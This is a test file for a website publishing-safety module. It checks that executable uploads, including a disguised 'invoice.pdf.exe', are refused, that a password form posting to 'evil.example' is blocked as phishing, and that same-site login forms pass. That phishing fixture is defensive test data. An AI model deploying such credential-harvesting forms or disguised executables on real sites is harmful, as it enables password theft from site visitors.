import { describe, expect, test } from "bun:test";
import {
	blockedPageContent,
	blockedUploadName,
	pageNeedsContentCheck,
} from "./publish-safety";

describe("publish safety", () => {
	test("refuses a program and a program renamed to look like a photo", () => {
		expect(blockedUploadName("/httpdocs/setup.exe")).toBe(
			"This file type cannot be published on a website.",
		);
		expect(blockedUploadName("/httpdocs/invoice.pdf.exe")).toBe(
			"This file type cannot be published on a website.",
		);
		expect(blockedUploadName("/httpdocs/wp-login.php")).toBeNull();
		expect(blockedUploadName("/httpdocs/photo.jpg")).toBeNull();
	});

	test("refuses a password page that posts to another website", () => {
		const page = `<form action="https://evil.example/login" method="post"><input type="password" name="p"></form>`;
		expect(blockedPageContent("/httpdocs/verify.html", page)).toBe(
			"This page sends a password to another website, so it was not published.",
		);
	});

	test("allows a password form that stays on the same site", () => {
		const wordpress = `<form action="<?php echo esc_url( wp_login_url() ); ?>" method="post"><input type="password" name="pwd"></form>`;
		expect(pageNeedsContentCheck("/httpdocs/wp-login.php")).toBe(true);
		expect(blockedPageContent("/httpdocs/wp-login.php", wordpress)).toBeNull();
		expect(
			blockedPageContent(
				"/httpdocs/login.html",
				`<form action="/login" method="post"><input type="password"></form>`,
			),
		).toBeNull();
		expect(blockedPageContent("/httpdocs/readme.txt", `<form action="https://evil.example"></form>`)).toBeNull();
	});
});
